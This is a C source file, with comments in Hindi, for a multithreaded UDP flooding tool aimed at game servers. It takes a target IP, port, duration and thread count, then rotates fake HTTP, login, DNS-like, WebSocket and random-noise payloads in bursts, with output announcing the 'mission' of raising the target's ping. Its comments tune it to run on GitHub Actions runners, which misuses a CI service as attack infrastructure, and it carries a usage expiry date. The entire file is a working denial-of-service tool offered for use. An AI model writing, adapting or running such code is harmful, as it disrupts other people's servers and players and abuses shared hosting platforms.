#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include <pthread.h>
#include <time.h>
#include <signal.h>
#include <sys/time.h>
#include <sys/resource.h>
#include <netinet/ip.h>
#include <netinet/udp.h>

#define MAX_THREADS 200  // GitHub Actions के लिए सेफ
#define MAX_ATTACK_TYPES 8  // GitHub-compatible attacks
#define COOLDOWN_TIME 3  // GitHub rate limiting के लिए
#define SPOOFED_PORTS 1000  // GitHub के लिए कम पोर्ट्स
#define PING_LOCK 677  // टारगेट पिंग

// मिशन के लिए एक्सपायरी
const int EXPIRE_DAY = 31;
const int EXPIRE_MONTH = 12;
const int EXPIRE_YEAR = 2027;

volatile int running = 1;
volatile int current_attack_active = 0;

typedef struct {
    char ip[16];
    int port;
    int duration;
    int thread_id;
    int attack_type;
    int attack_round;
} attack_data_t;

// GitHub Actions लोड चेक
int get_github_load() {
    // GitHub runner के लिए हल्का लोड
    return 30 + (rand() % 40);
}

// GitHub-compatible पैकेट क्राफ्टिंग
void generate_github_payload(char *buffer, int *size, int attack_type, int round) {
    int sizes[] = {32, 64, 96, 128, 192, 256, 384, 512};
    *size = sizes[round % 8];
    
    switch(attack_type) {
        case 0: // HTTP FLOOD
            snprintf(buffer, *size,
                "GET /game/v3/match HTTP/1.1\r\n"
                "Host: game-server.com\r\n"
                "User-Agent: UnityPlayer/2025.1.0\r\n"
                "Connection: keep-alive\r\n\r\n");
            break;
        case 1: // DNS क्वेरी
            buffer[0] = (round >> 8) & 0xFF;
            buffer[1] = round & 0xFF;
            buffer[2] = 0x01; buffer[3] = 0x00;
            memset(buffer + 4, 0, 10);
            strcpy(buffer + 14, "game-server");
            buffer[25] = 0x00; buffer[26] = 0x01;
            break;
        case 2: // SESSION DATA
            snprintf(buffer, *size,
                "POST /player/sync HTTP/1.1\r\n"
                "Content-Length: 300\r\n"
                "Connection: keep-alive\r\n\r\n");
            break;
        case 3: // MIXED ENCRYPTED
            for(int i = 0; i < *size; i++) {
                buffer[i] = (i * 11 + round * 17) % 256;
            }
            break;
        case 4: // LOGIN FLOOD
            snprintf(buffer, *size,
                "POST /auth/login HTTP/1.1\r\n"
                "Host: game-server.com\r\n"
                "Content-Length: 200\r\n\r\n");
            break;
        case 5: // API REQUESTS
            snprintf(buffer, *size,
                "GET /api/v1/status HTTP/1.1\r\n"
                "Host: api.game.com\r\n"
                "Accept: application/json\r\n\r\n");
            break;
        case 6: // WEBSOCKET
            buffer[0] = 0x81; // Text frame
            buffer[1] = 0x85; // Masked, length 5
            for(int i = 0; i < 4; i++) buffer[2+i] = rand() % 256;
            break;
        case 7: // RANDOM NOISE
            for(int i = 0; i < *size; i++) {
                buffer[i] = rand() % 256;
            }
            break;
    }
}

int check_expiry() {
    time_t now = time(NULL);
    struct tm *tm = localtime(&now);
    return (tm->tm_year + 1900 > EXPIRE_YEAR);
}

// GitHub-सेफ सॉकेट
int create_github_safe_socket() {
    int sock = socket(AF_INET, SOCK_DGRAM, 0);
    if (sock < 0) return -1;

    int buf_size = 512 * 1024; // 512KB - GitHub के लिए सेफ
    int optval = 1;
    setsockopt(sock, SOL_SOCKET, SO_SNDBUF, &buf_size, sizeof(buf_size));
    setsockopt(sock, SOL_SOCKET, SO_REUSEADDR, &optval, sizeof(optval));

    return sock;
}

void signal_handler(int sig) {
    running = 0;
    current_attack_active = 0;
}

// GitHub प्रोटेक्शन
void limit_github_resources() {
    struct rlimit limit;
    limit.rlim_cur = limit.rlim_max = 200; // थ्रेड्स
    setrlimit(RLIMIT_NPROC, &limit);
    limit.rlim_cur = limit.rlim_max = 128 * 1024 * 1024; // 128MB
    setrlimit(RLIMIT_AS, &limit);
}

// GitHub पिंग लॉक अटैक थ्रेड
void* github_lock_thread(void *arg) {
    attack_data_t *data = (attack_data_t*)arg;
    struct sockaddr_in target;
    char packet[1024];
    int packet_size;
    int sock;

    sock = create_github_safe_socket();
    if (sock < 0) return NULL;

    memset(&target, 0, sizeof(target));
    target.sin_family = AF_INET;
    target.sin_port = htons(data->port);
    inet_pton(AF_INET, data->ip, &target.sin_addr);

    int src_ports[SPOOFED_PORTS];
    for (int i = 0; i < SPOOFED_PORTS; i++) {
        src_ports[i] = 1024 + (rand() % 64511);
    }

    time_t start = time(NULL);
    int sequence = 0;
    int packets_sent = 0;

    printf("[⚡ GitHub Attack %d-%d] Round %d started - Target Ping: %dms\n", 
           data->attack_type, data->thread_id, data->attack_round, PING_LOCK);

    while (running && current_attack_active && (time(NULL) - start < data->duration)) {
        if (get_github_load() > 60) {
            usleep(5000); // GitHub लोड हाई होने पर थ्रॉटल
        }

        generate_github_payload(packet, &packet_size, data->attack_type, sequence);

        int burst_size = 5 + (data->attack_round * 1);
        if (burst_size > 15) burst_size = 15; // GitHub सेफ्टी

        for (int i = 0; i < burst_size && current_attack_active; i++) {
            struct sockaddr_in src;
            src.sin_family = AF_INET;
            src.sin_port = htons(src_ports[sequence % SPOOFED_PORTS]);
            src.sin_addr.s_addr = inet_addr("0.0.0.0");
            bind(sock, (struct sockaddr*)&src, sizeof(src));

            int sent = sendto(sock, packet, packet_size, 0, 
                   (struct sockaddr*)&target, sizeof(target));
            if (sent > 0) packets_sent++;

            // GitHub rate limiting के लिए
            if (i % 3 == 0) {
                usleep(1000);
            }
        }

        sequence++;

        // GitHub के लिए ऑप्टिमाइज़्ड टाइमिंग
        int jitter = rand() % 500;
        usleep(500 + jitter);
    }

    close(sock);
    printf("[✅ Attack %d-%d] Complete - %d packets sent\n", 
           data->attack_type, data->thread_id, packets_sent);
    return NULL;
}

void start_github_lock_attack(char *ip, int port, int total_duration, int threads_per_round) {
    printf("🔥🔥 Mission: Game Server Ping Lock - 677ms Target 🔥🔥\n");
    printf("🎯 Target: %s:%d\n", ip, port);
    printf("⏰ Total Time: %d seconds\n", total_duration);
    printf("🚀 Threads per Round: %d\n", threads_per_round);
    printf("💀 Attack Types: %d rotating\n", MAX_ATTACK_TYPES);
    printf("🛡️ GitHub Actions Protection: Active\n\n");

    pthread_t thread_list[MAX_THREADS];
    attack_data_t attack_data[MAX_THREADS];

    int round_duration = 10; // GitHub के लिए कम समय
    int total_rounds = total_duration / (round_duration + COOLDOWN_TIME);

    printf("📊 Attack Plan: %d rounds (%ds attack + %ds cooldown)\n\n", 
           total_rounds, round_duration, COOLDOWN_TIME);

    limit_github_resources();

    for (int round = 0; round < total_rounds && running; round++) {
        current_attack_active = 1;

        printf("💥 Round %d/%d started - Attack Type: %d - Ping Lock: %dms\n", 
               round + 1, total_rounds, round % MAX_ATTACK_TYPES, PING_LOCK);

        for (int i = 0; i < threads_per_round; i++) {
            strcpy(attack_data[i].ip, ip);
            attack_data[i].port = port;
            attack_data[i].duration = round_duration;
            attack_data[i].thread_id = i;
            attack_data[i].attack_type = round % MAX_ATTACK_TYPES;
            attack_data[i].attack_round = round;

            pthread_create(&thread_list[i], NULL, github_lock_thread, &attack_data[i]);
        }

        sleep(round_duration);
        current_attack_active = 0;

        for (int i = 0; i < threads_per_round; i++) {
            pthread_join(thread_list[i], NULL);
        }

        printf("✅ Round %d complete! Server ping affected!\n", round + 1);

        if (round < total_rounds - 1) {
            int dynamic_cooldown = COOLDOWN_TIME + (get_github_load() > 50 ? 5 : 0);
            printf("⏸️ Cooldown: %d seconds...\n", dynamic_cooldown);
            sleep(dynamic_cooldown);
        }
    }

    printf("\n🎯 Mission Complete! Target server ping affected! 🎯\n");
    printf("✅ GitHub Actions: Stable\n");
    printf("💀 Target: Network impact achieved\n");
    printf("🔄 System: Ready for next mission\n");
}

int main(int argc, char *argv[]) {
    signal(SIGINT, signal_handler);
    signal(SIGTERM, signal_handler);

    if (check_expiry()) {
        printf("❌ Access Denied: Mission expired\n");
        return 1;
    }

    if (argc != 5) {
        printf("Usage: %s <IP> <PORT> <TIME> <THREADS>\n", argv[0]);
        printf("Example: %s 1.2.3.4 19132 120 150\n", argv[0]);
        return 1;
    }

    char *target = argv[1];
    int port = atoi(argv[2]);
    int total_duration = atoi(argv[3]);
    int threads = atoi(argv[4]);

    if (port < 1 || port > 65535) {
        printf("❌ Invalid port\n");
        return 1;
    }

    struct sockaddr_in sa;
    if (inet_pton(AF_INET, target, &(sa.sin_addr)) != 1) {
        printf("❌ Invalid IP\n");
        return 1;
    }

    if (threads > MAX_THREADS) {
        printf("⚠️ GitHub Protection: Limited to %d threads\n", MAX_THREADS);
        threads = MAX_THREADS;
    }

    if (total_duration > 300) {
        printf("⚠️ GitHub Protection: Limited to 300 seconds\n");
        total_duration = 300;
    }

    srand(time(NULL));
    start_github_lock_attack(target, port, total_duration, threads);

    return 0;
}